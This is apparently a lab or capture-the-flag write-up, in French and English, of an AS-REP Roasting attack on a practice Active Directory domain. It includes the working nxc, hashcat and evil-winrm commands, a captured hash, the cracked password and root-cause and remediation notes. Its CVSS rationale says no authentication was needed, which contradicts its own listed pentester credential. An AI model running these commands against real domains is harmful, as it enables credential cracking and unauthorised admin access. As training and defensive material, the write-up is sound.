---
subtitle: No preauth needed
Type of vulnerabilities: AS-REP Roasting, T1558.004
author: Menoret Titouan, Hamet Hugo
---
## Executive Summary

Un compte du domaine était configuré sans pré-authentification Kerberos requise, permettant de récupérer son hash AS-REP sans aucune authentification préalable. Ce hash a été cassé hors-ligne, donnant un accès administrateur sur une machine du domaine.

## Investigation & Technical Analysis

### Technical Incident Overview

Exploitation d'un compte avec l'attribut "Do not require Kerberos preauthentication" activé pour récupérer un hash AS-REP, le casser hors-ligne, puis se connecter avec le mot de passe en clair obtenu.

### Scope & Methodology

> **Prerequisites:**  
> -> Utilisateur `pentester:Password123!`

Rappel du principe (AS-REP Roasting) : un compte configuré sans pré-authentification Kerberos répond à une requête AS_REQ par un message AS_REP contenant des données chiffrées avec la clé dérivée du mot de passe de l'utilisateur, qui peuvent ensuite être cassées hors-ligne.

Outils utilisés : `nxc ldap`, `hashcat`, `nxc winrm`, `evil-winrm-py`.

### Attack Chain & Detailed Findings

AS-REP Roasting: [T1558.004](https://attack.mitre.org/detectionstrategies/DET0113/)

```
$ nxc ldap $TARGET -u $USER -p $PASSWORD --asreproast output.txt
$ cat output.txt
$krb5asrep$23$j.vabre@HOUNDLABS.EPI:601e592e24e29c2977b85bc9baa9de13$2cf45867faca6f77fd200f115a9131f504cb3ae54df4cf2451feb7c706c97adc97005f60e87693485baecfc543d8b7401ad399e2037e68012c9837bf19cbd9e9268c970eb67fc79fea762fbcce28577d4a3edf285fffdc6e59dc32bb6a34b2582101f24b9b92836721ad26b5d2e9dc641c641096e0c880004fde4b66e92bcdac6287d2da215663825d22aa59995b29e919158d4e07b111d676f7a41d785f1e105073bb1c236df7635bfcffe391d91bd57cfdd8592285d6c2054f098f390e6499b9c0f2d4c1fcb564c780328dfa19c5aea73b16d42377aebf9b29762d6d5bf7ba484a9e8d8a121bb28c6b6ec19940
```

We know that the user `j.vabre` isn't configured with pre-auth. Let's crack the hash using `hashcat` to get his password :

```
$ hashcat -m18200 output.txt /opt/lists/rockyou.txt
-> Coffee4me!
```

Let's connect as `j.vabre` and get our flag now: ✅

```
$ nxc winrm "10.42.0.0/24" -u j.vabre -p 'Coffee4me!'
WINRM 10.42.0.157 5985 SIRIUS [+] HOUNDLABS.EPI\j.vabre:Coffee4me! (admin)*
$ evil-winrm-py --ip 10.42.0.157 -u j.vabre -p 'Coffee4me!'
PS C:\Users\j.vabre\Documents> cat ../Desktop/flag1.txt
```

### Root Cause Analysis

Le compte `j.vabre` était configuré avec l'attribut `DONT_REQ_PREAUTH` actif, combiné à un mot de passe faible (`Coffee4me!`) cassable via rockyou.txt.

### Indicators of Compromise

- Compte compromis : `j.vabre`
- Hôte compromis : `SIRIUS` (10.42.0.157)
- Fichier : `output.txt` (hash AS-REP)

## Impact Analysis

CVSS estimé : critical (AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H) 9.9 — accès admin obtenu sans aucune authentification préalable au réseau, uniquement via une requête LDAP non authentifiée.

## Remediation & Recommendations

- Désactiver l'option "Do not require Kerberos preauthentication".
- Forcer des mots de passe forts sur tous les comptes.

## Appendices

Hash AS-REP complet et commandes : voir blocs ci-dessus.
Documentation : > https://www.netexec.wiki/ldap-protocol/asreproast

